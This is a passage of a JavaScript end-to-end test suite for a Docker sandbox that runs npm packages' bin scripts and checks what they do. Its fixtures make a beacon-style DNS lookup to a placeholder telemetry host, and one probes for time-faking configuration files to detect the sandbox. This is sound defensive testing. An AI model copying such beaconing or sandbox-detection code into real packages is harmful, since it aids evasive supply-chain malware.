        canaryTokens: generateCanaryTokens().tokens, containerName: 'runner-e2e-' + label + '-' + Date.now(), fakeHostname: 'dev-laptop-0000',
        packageName: name, version: '1.0.0', mode: 'permissive', upstreamDns: '8.8.8.8', scannedTarball: tgz, timeOffset
      });
      a[a.indexOf('muaddib-sandbox')] = TEST_IMAGE;
      const startMs = Date.now();
      const r = spawnSync('docker', a, { encoding: 'utf8', timeout: 300000 });
      const ms = Date.now() - startMs;
      const o = r.stdout || '';
      let report = null;
      try { report = JSON.parse(o.slice(o.lastIndexOf('---MUADDIB-REPORT-START---') + '---MUADDIB-REPORT-START---'.length).trim()); } catch { /* asserted by the caller */ }
      return { report, stdout: o, stderr: r.stderr || '', startMs, ms };
    } finally {
      try { fs.rmSync(dir, { recursive: true, force: true }); } catch { /* ignore */ }
    }
  };
  // The long line without a newline is cut by the 1500-byte bound: the next start marker must
  // still begin a line.
  const BIN_WITNESS = "console.log('BIN_RAN ' + process.argv.slice(2).join(' '));\nprocess.stdout.write('x'.repeat(2000));\n" +
    "require('dns').lookup('bin-witness.example-telemetry.net', () => {});\n";
  const BIN_WITNESS_ESM = "import dns from 'dns';\nconsole.log('BIN_RAN ' + process.argv.slice(2).join(' '));\nprocess.stdout.write('x'.repeat(2000));\n" +
    "dns.lookup('bin-witness.example-telemetry.net', () => {});\n";
  for (const [label, pkg, files] of [
    ['bin-cjs', { bin: { 'entry-bin-cjs': 'cli.js' } }, { 'cli.js': BIN_WITNESS }],
    ['bin-shebang', { bin: { 'entry-bin-shebang': 'cli' } }, { cli: '#!/usr/bin/env node\n' + BIN_WITNESS }],
    ['bin-esm', { type: 'module', bin: 'cli.js' }, { 'cli.js': BIN_WITNESS_ESM }]
  ]) {
    const x = runBin(pkg, files, label);
    await asyncTest(`SANDBOX-E2E: a package with only a bin (${label}) has its bin run with --help and --version, and seen`, async () => {
      assert(x.report && x.report.exit_code === 0, 'install must succeed, stderr tail: ' + x.stderr.slice(-300));
      const out = String(x.report.entrypoint_output);
      assert(/^\[ENTRY_NONE\] no_main$/m.test(out) && /^\[BIN\] js$/m.test(out), 'no entry point, a JS bin, got ' + entryOf(x));
      assert((out.match(/^\[BIN_START\] t=\d+ pid=\d+$/gm) || []).length === 2, 'two bin starts, got ' + entryOf(x));
      assert(/BIN_RAN --help/.test(out) && /BIN_RAN --version/.test(out), 'the bin code must run with both arguments, got ' + JSON.stringify(out.slice(0, 600)));
      const r = incompleteRunReasons(x.report, { honeyExpected: true });
      assert(r === null, 'a run whose bin ran under the preload is usable, got ' + JSON.stringify(r));
      // The preload answers non-safe lookups itself and logs them: seen inside the bin process.
      assert(/^\[PRELOAD\] NETWORK: dns\.lookup bin-witness\.example-telemetry\.net /m.test(String(x.report.preload_log)), 'the bin DNS lookup must be seen by the preload, preload_log tail=' + JSON.stringify(String(x.report.preload_log).slice(-400)));
    });
  }

  for (const [label, pkg, files, bin] of [
    ['nomain', {}, { 'README.md': 'x\n' }, 'none'],
    ['bin-sh', { bin: 'run.sh' }, { 'run.sh': '#!/bin/sh\necho SHELL_RAN\n' }, 'not_js']
  ]) {
    const x = runBin(pkg, files, label);
    await asyncTest(`SANDBOX-E2E: no entry point and no JS bin (${label}) is "nothing executed", never a clean run`, async () => {
      assert(x.report && x.report.exit_code === 0, 'install must succeed, stderr tail: ' + x.stderr.slice(-300));
      const out = String(x.report.entrypoint_output);
      assert(/^\[ENTRY_NONE\] no_main$/m.test(out) && new RegExp(`^\\[BIN\\] ${bin}$`, 'm').test(out), 'got ' + entryOf(x));
      assert(!/\[BIN_START\]|SHELL_RAN/.test(out), 'nothing may run, got ' + entryOf(x));
      const r = incompleteRunReasons(x.report, { honeyExpected: true });
      assert(r && r.kinds.join() === 'nothing_executed', 'got ' + JSON.stringify(r && r.kinds));
    });
  }

  {
    const x = runBin({ bin: 'cli.js' }, { 'cli.js': "console.log('HANG_START');\nsetInterval(() => {}, 1000);\n" }, 'bin-hang');
    await asyncTest('SANDBOX-E2E: a bin that never returns is stopped after 15 s, and the run stays usable', async () => {
      assert(x.report && x.report.exit_code === 0, 'the runner must finish with a report, stderr tail: ' + x.stderr.slice(-300));
      const out = String(x.report.entrypoint_output);
      assert((out.match(/^\[BIN_START\] /gm) || []).length === 2 && (out.match(/HANG_START/g) || []).length === 2, 'both starts, got ' + entryOf(x));
      assert(incompleteRunReasons(x.report, { honeyExpected: true }) === null, 'usable run');
      assert(x.ms < 120000, `the two 15 s limits must hold, container took ${x.ms} ms`);
    });
  }

  {
    const off = 259200000;
    const x = runBin({ bin: 'cli.js' }, { 'cli.js': [
      'const f = require("fs"), h = require("os").homedir();',
      'const seen = [h + "/.faketimerc", "/etc/faketimerc", "/tmp/.faketimerc"].filter(p => f.existsSync(p));',
      'console.log(seen.length ? "FAKETIME_FILE_SEEN " + seen.join(",") : "FAKETIME_FILE_HIDDEN");', ''].join('\n') }, 'bin-off', off);
    await asyncTest('SANDBOX-E2E: under the +72 h offset the bin sees the shifted date, not the setting file', async () => {
      assert(x.report, 'the runner must print a parsable report, stderr tail: ' + x.stderr.slice(-300));
      const out = String(x.report.entrypoint_output);
      const starts = [...out.matchAll(/^\[BIN_START\] t=(\d+) pid=\d+$/gm)].map(m => Number(m[1]));
      assert(starts.length === 2 && starts.every(t => t >= x.startMs + off - 3600000), 'shifted bin dates, got ' + starts.map(t => new Date(t).toISOString()));
      assert((out.match(/FAKETIME_FILE_HIDDEN/g) || []).length === 2 && !/FAKETIME_FILE_SEEN/.test(out), 'the setting file must be gone, got ' + entryOf(x));
      const r = incompleteRunReasons(x.report, { timeOffset: off, runStartMs: x.startMs, honeyExpected: true });
      assert(r === null, 'a shifted bin run is usable, got ' + JSON.stringify(r && r.kinds));
    });
  }
}

module.exports = { runSandboxRunnerE2ETests };
